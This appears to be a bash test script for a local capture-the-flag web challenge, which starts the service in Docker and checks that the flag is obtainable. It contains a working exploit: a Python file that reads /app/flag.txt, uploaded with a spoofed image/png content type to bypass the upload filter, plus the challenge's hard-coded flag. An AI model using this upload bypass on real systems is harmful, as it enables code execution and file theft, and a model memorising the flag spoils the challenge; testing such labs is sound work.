#!/usr/bin/env bash
set -e
cd "$(dirname "$0")"
PORT=8006
FLAG="OWL{upl04d_byp4ss_m1m3_sp00f_6a8b9c}"
BASE="http://127.0.0.1:$PORT"
echo "=== challenge-06-upload-please ==="
docker compose up -d --build
for i in $(seq 1 30); do curl -sf $BASE/ >/dev/null && break || sleep 1; done
echo "[+] homepage up"
# homepage should not leak flag
if curl -sf $BASE/ | grep -q "$FLAG"; then echo "FAIL flag leaked on homepage"; exit 1; fi
echo "[+] homepage not leaking"
# try normal image type rejected for .py without spoof
# upload pwn.py with spoofed content-type
cat > /tmp/pwn06.py <<'PY'
import os
print(open('/app/flag.txt').read().strip())
PY
curl -sf -F "file=@/tmp/pwn06.py;type=image/png" $BASE/upload | grep -q "File uploaded" || { echo "FAIL upload bypass"; docker compose logs; exit 1; }
echo "[+] upload bypass OK"
if ! curl -sf $BASE/uploads/pwn06.py | grep -q "$FLAG"; then echo "FAIL flag not via uploaded file"; curl -s $BASE/uploads/pwn06.py; exit 1; fi
echo "[PASS] flag obtained via upload"
docker compose down
